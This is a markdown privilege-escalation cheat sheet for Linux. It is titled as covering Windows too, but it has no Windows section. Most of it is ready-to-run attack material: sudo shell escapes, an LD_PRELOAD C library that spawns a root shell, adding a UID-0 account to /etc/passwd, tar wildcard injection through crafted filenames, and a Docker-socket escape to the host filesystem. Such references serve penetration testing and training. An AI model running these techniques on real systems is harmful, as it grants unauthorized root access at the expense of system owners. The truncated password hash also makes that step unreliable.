# Linux & Windows Privilege Escalation Guide

Based on Ignite Technologies Privilege Escalation methodology, this reference covers reliable privilege escalation paths.

## 1. Linux Enumeration Checklist
- Current privileges: `id`, `whoami`, `sudo -l`
- Kernel version: `uname -a`, `cat /etc/os-release`
- SUID binaries: `find / -perm -u=s -type f 2>/dev/null`
- Linux Capabilities: `getcap -r / 2>/dev/null`
- Scheduled tasks: `cat /etc/crontab`, `ls -la /etc/cron.*`, `crontab -l`
- Internal network listeners: `ss -tulpn` or `netstat -antup`
- Writable files: `find / -writable -type f 2>/dev/null | grep -v "/proc/" | grep -v "/sys/"`

## 2. Exploitation Vectors
- **Sudo Misconfigurations (`sudo -l`)**:
  - If `NOPASSWD: /usr/bin/find`: `sudo find . -exec /bin/sh \; -quit`
  - If `NOPASSWD: /usr/bin/vim`: `sudo vim -c ':!/bin/sh'`
  - If `NOPASSWD: ALL` or environment preserves `env_keep += LD_PRELOAD`:
    Compile shared object overriding `_init()`:
    ```c
    #include <stdio.h>
    #include <sys/types.h>
    #include <unistd.h>
    void _init() {
        setuid(0);
        setgid(0);
        system("/bin/sh");
    }
    ```
    Compile: `gcc -fPIC -shared -nostartfiles -o /tmp/lib.so /tmp/lib.c`
    Run: `sudo LD_PRELOAD=/tmp/lib.so <allowed_binary>`

- **SUID Binaries (GTFOBins)**:
  - Check binary against [GTFOBins](https://gtfobins.github.io/).
  - Common binaries: `nmap`, `bash`, `cp`, `find`, `python`, `env`, `pkexec`.

- **Writable `/etc/passwd`**:
  Generate password hash: `openssl passwd -1 -salt root password123`
  Append to `/etc/passwd`: `echo "root2:$1$root$0h8Yq...:0:0:root:/root:/bin/bash" >> /etc/passwd`
  Switch user: `su root2` with password `password123`.

- **Cron Wildcard Injection**:
  If crontab runs: `tar czf /tmp/backup.tar.gz *` in `/home/user`:
  In `/home/user`:
  `touch -- "--checkpoint=1"`
  `touch -- "--checkpoint-action=exec=sh exploit.sh"`
  When tar runs, it interprets the filenames as command-line flags and executes `exploit.sh` as root!

- **Docker Socket Abuse**:
  If user is in `docker` group or `/var/run/docker.sock` is writable:
  `docker run -v /:/host -it ubuntu chroot /host /bin/bash`
